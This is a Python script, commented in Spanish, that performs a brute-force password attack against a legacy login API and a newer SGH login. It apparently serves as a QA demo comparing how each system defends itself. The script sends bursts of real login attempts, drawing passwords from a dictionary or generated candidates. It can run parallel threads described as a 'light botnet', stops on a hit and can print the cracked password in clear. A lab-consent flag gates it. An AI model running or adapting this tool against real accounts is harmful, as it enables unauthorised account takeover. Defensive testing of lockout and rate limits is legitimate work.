#!/usr/bin/env python3
"""
Simulación de ataque por fuerza bruta (laboratorio) — legacy vs SGH.

Envía ráfagas reales de POST con claves del diccionario, mide cuándo aparece
la primera defensa (límite por IP / bloqueo de cuenta) y genera un informe para demo.
"""
from __future__ import annotations

import argparse
import json
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path
from typing import Iterable

from comparador_ingreso import (
    Informe,
    aplicar_correccion_legacy_qa_en_config,
    cargar_claves,
    cargar_config,
    contexto_ssl,
    escribir_informe_markdown,
    es_exito_hasta_perfil,
    intentar_legacy,
    intentar_sgh,
    resumir,
    validar_config_demo,
)
from generador_claves import ALFABETO_DEMO, generar_candidatos, md5_hex_legado


def expandir_claves(base: list[str], cantidad: int) -> list[str]:
    if cantidad <= len(base):
        return base[:cantidad]
    salida = list(base)
    sufijo = 0
    while len(salida) < cantidad:
        salida.append(f"fb-{sufijo:04d}")
        sufijo += 1
    return salida


def parsear_args(argv: Iterable[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Simulación de fuerza bruta contra login legacy y/o SGH (solo QA)."
    )
    parser.add_argument("--config", type=Path, default=Path(__file__).with_name("config.ejemplo.json"))
    parser.add_argument(
        "--validar-config",
        action="store_true",
        help="Comprueba legacy.baseUrl (API) y sgh.baseUrl (Razor) sin atacar; requiere --acepto-laboratorio.",
    )
    parser.add_argument("--rut", default=None, help="RUT de usuario de prueba en QA.")
    parser.add_argument(
        "--diccionario",
        type=Path,
        default=None,
        help="Archivo con una clave por línea (omitir si usa --generar-claves).",
    )
    parser.add_argument(
        "--generar-claves",
        action="store_true",
        help="Generar candidatos automáticos (longitud 3–10, útil vs legacy MD5).",
    )
    parser.add_argument("--longitud-min", type=int, default=3, help="Mínimo de caracteres por candidato generado.")
    parser.add_argument("--longitud-max", type=int, default=10, help="Máximo de caracteres (típico legado: 10).")
    parser.add_argument(
        "--minimo-tipos",
        type=int,
        default=0,
        help="Si >0, solo claves de longitud-max con al menos N tipos (a-z, A-Z, 0-9, símbolo). Ej: 3.",
    )
    parser.add_argument(
        "--alfabeto",
        type=str,
        default=ALFABETO_DEMO,
        help="Caracteres para --generar-claves (por defecto a-z + 0-9).",
    )
    parser.add_argument("--cantidad", type=int, default=30, help="Número de intentos del ataque.")
    parser.add_argument("--objetivo", choices=("legacy", "sgh", "ambos"), default="ambos")
    parser.add_argument("--pausa-ms", type=int, default=0, help="0 = ráfaga máxima (recomendado en demo).")
    parser.add_argument(
        "--paralelo-legacy",
        type=int,
        default=1,
        help="Hilos concurrentes solo contra legacy (simula botnet ligera).",
    )
    parser.add_argument("--informe", type=Path, default=None)
    parser.add_argument(
        "--acepto-laboratorio",
        action="store_true",
        help="Obligatorio: confirma entorno autorizado (no producción).",
    )
    parser.add_argument("--silencioso", action="store_true", help="Sin salida línea a línea.")
    parser.add_argument(
        "--hasta-perfil",
        action=argparse.BooleanOptionalAction,
        default=True,
        help="Detener al llegar a selección de perfil (clave en el diccionario).",
    )
    parser.add_argument(
        "--mostrar-clave",
        action="store_true",
        help="Si hay acierto, imprimir la clave en claro en el JSON (solo laboratorio).",
    )
    return parser.parse_args(list(argv) if argv is not None else None)


def log_linea(mensaje: str, silencioso: bool) -> None:
    if not silencioso:
        print(mensaje, file=sys.stderr, flush=True)


def ejecutar_secuencia_sgh(
    config: dict,
    rut: str,
    claves: list[str],
    timeout: float,
    ctx,
    inicio: float,
    silencioso: bool,
    informe: Informe,
    pausa_ms: int,
    hasta_perfil: bool,
) -> None:
    cookies: dict[str, str] = {}
    for indice, clave in enumerate(claves, start=1):
        resultado = intentar_sgh(config, rut, clave, indice, timeout, ctx, cookies)
        resultado.instante = time.perf_counter() - inicio
        informe.agregar(resultado)
        log_linea(
            f"[SGH {indice:03d}] {resultado.milisegundos:6.0f} ms  {resultado.categoria:24s}  {resultado.detalle[:120]}",
            silencioso,
        )
        if resultado.categoria == "error_config":
            log_linea(
                "\nAtaque SGH detenido: corrija sgh.baseUrl en config.local.json "
                "(login Razor, no sghqa React). Ver DEMO-FUERZA-BRUTA.md.\n",
                silencioso,
            )
            break
        if hasta_perfil and es_exito_hasta_perfil(resultado.categoria):
            informe.registrar_acierto(indice, clave)
            log_linea(
                f"\n>>> SGH: clave del diccionario aceptada en intento {indice} (pantalla de perfil).\n",
                silencioso,
            )
            break
        if pausa_ms > 0 and indice < len(claves):
            time.sleep(pausa_ms / 1000.0)


def ejecutar_secuencia_legacy(
    config: dict,
    rut: str,
    claves: list[str],
    timeout: float,
    ctx,
    inicio: float,
    silencioso: bool,
    informe: Informe,
    paralelo: int,
    hasta_perfil: bool,
) -> None:
    if paralelo <= 1:

        def un_intento(emparejado: tuple[int, str]) -> bool:
            indice, clave = emparejado
            resultado = intentar_legacy(config, rut, clave, indice, timeout, ctx)
            resultado.instante = time.perf_counter() - inicio
            informe.agregar(resultado)
            log_linea(
                f"[LEG {indice:03d}] {resultado.milisegundos:6.0f} ms  {resultado.categoria:24s}  {resultado.detalle[:120]}",
                silencioso,
            )
            if resultado.categoria == "error_config":
                log_linea(
                    "\nLegacy detenido: legacy.baseUrl debe ser https://apisghqa.nwr-it.cl "
                    "(no https://sghqa.nwr-it.cl). Pruebe --validar-config --objetivo legacy\n",
                    silencioso,
                )
                return False
            if hasta_perfil and es_exito_hasta_perfil(resultado.categoria):
                informe.registrar_acierto(indice, clave)
                log_linea(
                    f"\n>>> Legacy: clave del diccionario aceptada en intento {indice} (preauthenticate / perfiles).\n",
                    silencioso,
                )
                return False
            return True

        for item in enumerate(claves, start=1):
            if not un_intento(item):
                break
        return

    def tarea(emparejado: tuple[int, str]):
        indice, clave = emparejado
        resultado = intentar_legacy(config, rut, clave, indice, timeout, ctx)
        resultado.instante = time.perf_counter() - inicio
        return resultado

    with ThreadPoolExecutor(max_workers=paralelo) as pool:
        futuros = [pool.submit(tarea, (i, c)) for i, c in enumerate(claves, start=1)]
        for futuro in as_completed(futuros):
            resultado = futuro.result()
            informe.agregar(resultado)
            log_linea(
                f"[LEG {resultado.numero:03d}] {resultado.milisegundos:6.0f} ms  {resultado.categoria:24s}  {resultado.detalle[:80]}",
                silencioso,
            )


def main(argv: Iterable[str] | None = None) -> int:
    args = parsear_args(argv)
    if not args.acepto_laboratorio:
        raise SystemExit(
            "Debe indicar --acepto-laboratorio (ataque simulado solo en QA/staging autorizado)."
        )
    config = cargar_config(args.config)
    demo = config.get("demo", {})
    timeout = float(demo.get("timeoutSegundos", 30))

    aviso_legacy = aplicar_correccion_legacy_qa_en_config(config)
    if aviso_legacy:
        log_linea(aviso_legacy, args.silencioso)

    if args.validar_config:
        informe_val = validar_config_demo(config, objetivo=args.objetivo, timeout=timeout)
        print(json.dumps(informe_val, indent=2, ensure_ascii=False))
        return 0 if informe_val.get("listo_para_demo") else 2

    if not args.rut:
        raise SystemExit("Indique --rut o use --validar-config para probar URLs sin atacar.")
    if args.cantidad < 1 or args.cantidad > 5000:
        raise SystemExit("--cantidad debe estar entre 1 y 5000.")
    if args.longitud_min < 1 or args.longitud_max > 10:
        raise SystemExit("--longitud-max no puede superar 10; --longitud-min debe ser >= 1.")
    if args.longitud_max < args.longitud_min:
        raise SystemExit("--longitud-max debe ser >= --longitud-min.")

    if args.generar_claves:
        claves = generar_candidatos(
            args.cantidad,
            longitud_min=args.longitud_min,
            longitud_max=args.longitud_max,
            alfabeto=args.alfabeto,
            minimo_tipos=args.minimo_tipos,
        )
        if not args.silencioso and claves:
            ejemplo_md5 = md5_hex_legado(claves[0])
            log_linea(
                f"Generadas {len(claves)} claves ({args.longitud_min}-{args.longitud_max} chars). "
                f"Ejemplo: {claves[0]!r} → MD5 {ejemplo_md5}",
                False,
            )
    else:
        ruta_dic = args.diccionario or Path(__file__).with_name("diccionario_demo_fuerza_bruta.txt")
        base_claves = cargar_claves(ruta_dic, None)
        claves = expandir_claves(base_claves, args.cantidad)

    ctx_legacy = contexto_ssl(config.get("legacy", {}).get("verificarCertificadoTls", True))
    ctx_sgh = contexto_ssl(config.get("sgh", {}).get("verificarCertificadoTls", True))

    informe = Informe(rut=args.rut)
    inicio = time.perf_counter()

    log_linea(
        f"=== Ataque simulado: {args.cantidad} claves | objetivo={args.objetivo} | pausa={args.pausa_ms} ms ===",
        args.silencioso,
    )

    paralelo = args.paralelo_legacy
    if args.hasta_perfil and paralelo > 1:
        log_linea("Nota: --hasta-perfil fuerza legacy secuencial (paralelo=1).", args.silencioso)
        paralelo = 1

    if args.objetivo in ("legacy", "ambos"):
        ejecutar_secuencia_legacy(
            config["legacy"],
            args.rut,
            claves,
            timeout,
            ctx_legacy,
            inicio,
            args.silencioso,
            informe,
            paralelo if args.objetivo == "legacy" else 1,
            args.hasta_perfil,
        )

    if args.objetivo in ("sgh", "ambos"):
        if args.pausa_ms > 0:
            time.sleep(args.pausa_ms / 1000.0)
        ejecutar_secuencia_sgh(
            config["sgh"],
            args.rut,
            claves,
            timeout,
            ctx_sgh,
            inicio,
            args.silencioso,
            informe,
            args.pausa_ms,
            args.hasta_perfil,
        )

    resumen = resumir(informe, incluir_clave_plana=args.mostrar_clave)
    print(json.dumps(resumen, indent=2, ensure_ascii=False))

    informe_path = args.informe or Path("informe-ataque-fuerza-bruta.md")
    escribir_informe_markdown(informe, informe_path)
    log_linea(f"\nInforme guardado: {informe_path.resolve()}", args.silencioso)

    veredicto = resumen.get("veredicto_demo", {}).get("mensaje")
    if veredicto:
        log_linea(f"\n>>> {veredicto}", args.silencioso)

    return 0


if __name__ == "__main__":
    raise SystemExit(main())